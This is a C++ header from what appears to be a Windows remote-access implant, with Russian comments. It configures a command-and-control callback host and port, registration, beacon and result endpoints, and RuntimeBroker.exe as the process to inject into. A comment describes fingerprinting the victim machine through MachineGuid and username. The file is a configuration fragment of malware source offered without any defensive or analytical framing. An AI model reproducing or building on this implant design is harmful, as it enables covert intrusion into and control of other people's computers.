#pragma once
#include <windows.h>
#include <wininet.h>        
#include "crt/Mystring.h"
#include "crt/MyWstring.h"

// AGENT_ID больше не задаётся на этапе сборки:
// ID вычисляется на старте как UUIDv5(MachineGuid + username) —
// детерминированный, одинаковый при каждом запуске на данной машине.
// См. core/AgentId.h / ComputeAgentId().
#define LHOST                L"192.168.0.104"
#define LPORT                8443
#define REGISTER_ENDPOINT    L"/register"
#define BEACON_ENDPOINT      L"/beacon"
#define RESULT_ENDPOINT      L"/result"
#define INJECT_PATH          L"C:\\Windows\\System32\\RuntimeBroker.exe"

struct AgentConfig {
    MyString       AgentID;
    const wchar_t* HOST;
    INTERNET_PORT  PORT;
    const wchar_t* RegisterEndpoint;
    const wchar_t* BeaconLoopEndpoint;
    const wchar_t* ResultEndpoint;
    const wchar_t* pathToInject;
};

AgentConfig GetAgentConfig();